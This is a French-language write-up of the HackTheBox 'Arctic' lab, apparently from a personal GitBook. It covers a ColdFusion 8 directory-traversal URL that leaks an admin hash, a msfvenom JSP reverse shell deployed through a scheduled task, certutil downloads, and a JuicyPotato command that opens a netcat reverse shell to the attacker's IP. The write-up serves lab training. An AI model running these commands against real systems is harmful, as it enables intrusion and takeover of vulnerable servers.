---
description: >-
  Artic HackTheBox Easy Windows machine writeup covering Adobe ColdFusion 8 exploitation, directory traversal, hash cracking, and abusing Scheduled Tasks - Creating malicious JSP file, with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Artic HackTheBox Writeup
{% hint style="warning" %}
**Skills:**

* Adobe ColdFusion 8 Exploitation
* Directory Traversal Vulnerability
* Cracking Hashes
* Abusing Scheduled Tasks - Creating malicious JSP file
* Abusing SeImpersonate Privilege \[Privilege Escalation]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2390).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2391).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.11 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{828CC081-5D1C-4D91-8CB4-40097C21D66A}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard.

<figure><img src="../../../.gitbook/assets/{218DF000-6BE5-4540-B995-FC71349B6145}.png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p135,8500,49154 10.10.10.11 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2392).png" alt=""><figcaption></figcaption></figure>

## Adobe ColdFusion 8 Exploitation (Port 8500)

Nous observons un service d’administration accessible sur le port 8500 qui demande un nom d'utilisateur et un mot de passe pour se connecter à Adobe ColdFusion.

<figure><img src="../../../.gitbook/assets/{1CC3833D-F943-4B87-B71A-810A6E15C612}.png" alt=""><figcaption></figcaption></figure>

En recherchant des vulnérabilités associées dans `searchsploit`, nous trouvons un script d'exploitation pour une vulnérabilité de traversée de répertoires.

<figure><img src="../../../.gitbook/assets/image (2394).png" alt=""><figcaption></figcaption></figure>

`searchsploit -x multiple/remote/14641.py`

Ce script révèle une vulnérabilité LFI permettant d'accéder au fichier contenant le mot de passe :

<figure><img src="../../../.gitbook/assets/{9002146F-7B0B-4BC9-BF55-8A318BE79027}.png" alt=""><figcaption></figcaption></figure>

`http://10.10.10.11:8500/CFIDE/administrator/enter.cfm?locale=../../../../../../../../../../ColdFusion8/lib/password.properties%00en`

<figure><img src="../../../.gitbook/assets/{C324857D-C2B0-4828-BF53-0FD421F999DC}.png" alt=""><figcaption></figcaption></figure>

Le fichier contient la valeur suivante pour le mot de passe :

`password=2F635F6D20E3FDE0C53075A84B68FB07DCEC9B03`

<figure><img src="../../../.gitbook/assets/{26D824F1-FF54-4C1C-BADB-C652D5604BD0}.png" alt=""><figcaption></figcaption></figure>

### Crackage du Mot de Passe

{% embed url="https://crackstation.net/" %}

En utilisant CrackStation, nous déchiffrons ce hash, et le mot de passe est `happyday`. Nous pouvons maintenant nous connecter avec succès.

<figure><img src="../../../.gitbook/assets/{6CF3AD95-1FD7-4BC5-899C-C130B67C7DC5}.png" alt=""><figcaption></figcaption></figure>

### Création d'une Tâche Planifiée Malveillante

<figure><img src="../../../.gitbook/assets/{B28D3324-1AF6-4F19-AFF5-0136AE377EBA}.png" alt=""><figcaption></figcaption></figure>

Dans la section des tâches planifiées, nous allons créer une nouvelle tâche pour enregistrer un fichier malveillant dans le répertoire `C:\ColdFusion8\wwwroot\CFIDE`, auquel nous avons des droits en lecture/écriture.

<figure><img src="../../../.gitbook/assets/{0BAF15D5-5336-43E6-9C82-BD77E829DD05}.png" alt="" width="563"><figcaption></figcaption></figure>

**Création du Fichier JSP :** Puisque le serveur peut interpréter les fichiers JSP, nous allons générer un shell JSP avec `msfvenom` :

<figure><img src="../../../.gitbook/assets/image (2395).png" alt="" width="375"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2396).png" alt=""><figcaption></figcaption></figure>

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.10 LPORT=443 -f raw > shell.jsp
```

**Ajout d'une Nouvelle Tâche :** Nous configurons la tâche planifiée pour exécuter ce fichier malveillant.

<figure><img src="../../../.gitbook/assets/{0DBCE25D-C0E3-4281-8ED7-B7073989C3C1}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2399).png" alt="" width="563"><figcaption></figcaption></figure>

**Serveur HTTP pour Transférer le Fichier :** Pour transférer le fichier JSP, nous lançons un serveur HTTP sur notre machine :

```bash
python3 -m http.server 80
```

<figure><img src="../../../.gitbook/assets/{725CDDFC-ED0B-43B4-B444-789DEE05DE54}.png" alt=""><figcaption></figcaption></figure>

**Mise en Écoute et Exécution du Shell :** Nous nous mettons en écoute sur le port 443 pour recevoir le reverse shell, puis nous exécutons la tâche planifiée à l'adresse `/CFIDE/` :

```bash
rlwrap nc -nvlp 443
```

<figure><img src="../../../.gitbook/assets/image (2400).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2401).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2402).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### Abusing SeImpersonatePrivilege:

Nous avons constaté que l’utilisateur possède le privilège `SeImpersonatePrivilege`, ce qui le rend vulnérable à certaines techniques d'élévation de privilèges. La commande ci-dessous nous confirme la présence de ce privilège :

```bash
whoami /priv
```

<figure><img src="../../../.gitbook/assets/image (1145).png" alt=""><figcaption></figcaption></figure>

Pour exploiter cette vulnérabilité, nous utiliserons **JuicyPotato**, un outil bien connu pour abuser de ce privilège dans le contexte Windows.

**Téléchargement des Outils Nécessaires**

{% embed url="https://github.com/ohpe/juicy-potato/releases/tag/v0.1" %}

{% embed url="https://eternallybored.org/misc/netcat/" %}

**Démarrage d'un serveur HTTP** sur notre machine d'attaque pour servir les fichiers:

```bash
python3 -m http.server 8080
```

**Transfert des Fichiers vers la Machine Cible** en utilisant `certutil` :

```powershell
certutil.exe -f -urlcache -split http://10.10.14.10:8080/JP.exe
certutil.exe -f -urlcache -split http://10.10.14.10:8080/nc64.exe
```

<figure><img src="../../../.gitbook/assets/{7A5EA247-6705-4AE6-9179-CC05D7C19D62}.png" alt=""><figcaption></figcaption></figure>

**Exécution de JuicyPotato pour l’Privilege Escalation**

Nous allons maintenant exécuter JuicyPotato pour obtenir une session privilégiée. La commande suivante lance JuicyPotato, qui exécute `cmd.exe` avec des privilèges élevés et initie une connexion vers notre machine d'attaque via Netcat :

```powershell
.\JP.exe -t * -l 1337 -p C:\Windows\System32\cmd.exe -a "/c C:\Windows\Temp\privesc\nc.exe -e cmd 10.10.14.10 1234"
```

**Connexion à la Session Élevée**

Pour intercepter la connexion, nous nous mettons en écoute sur le port 1234 :

```bash
rlwrap nc -nvlp 1234
```

<figure><img src="../../../.gitbook/assets/image (1146).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (1147).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{331DA03E-2FE6-4869-BA88-2B442360EB86}.png" alt="" width="525"><figcaption></figcaption></figure>
